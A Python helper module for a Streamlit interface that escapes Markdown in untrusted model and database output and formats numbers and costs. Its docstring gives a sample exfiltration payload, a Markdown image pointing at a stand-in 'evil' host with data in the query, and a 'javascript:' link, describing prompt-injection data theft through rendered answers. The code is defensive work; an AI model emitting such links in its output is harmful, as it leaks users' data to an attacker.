"""Text helpers for the Streamlit UI.

Model and database output is untrusted. Streamlit renders strings as Markdown,
so an answer containing ``![x](https://evil/?data=...)`` would make every
viewer's browser fetch that URL (a classic prompt-injection exfiltration
channel), and ``[click](javascript:...)`` would render a link. ``md_escape``
backslash-escapes every Markdown control character, so untrusted text always
renders as the literal characters.
"""

from __future__ import annotations

import re

_MD_SPECIAL = re.compile(r"([\\`*_{}\[\]()<>#+\-.!|~:$&])")


def md_escape(text: str | None) -> str:
    if not text:
        return ""
    escaped = _MD_SPECIAL.sub(r"\\\1", str(text))
    # Line breaks stay visible without starting Markdown blocks.
    return escaped.replace("\n", "  \n")


def fmt_number(v: object) -> str:
    if v is None:
        return "\u2013"  # en dash
    if isinstance(v, bool):
        return str(v)
    if isinstance(v, int):
        return f"{v:,}"
    if isinstance(v, float):
        if abs(v) >= 1_000_000:
            return f"{v / 1_000_000:,.2f}M"
        return f"{v:,.2f}".rstrip("0").rstrip(".") if v != int(v) else f"{int(v):,}"
    return str(v)


def fmt_cost(usd: float) -> str:
    return "$0" if not usd else f"${usd:.4f}"
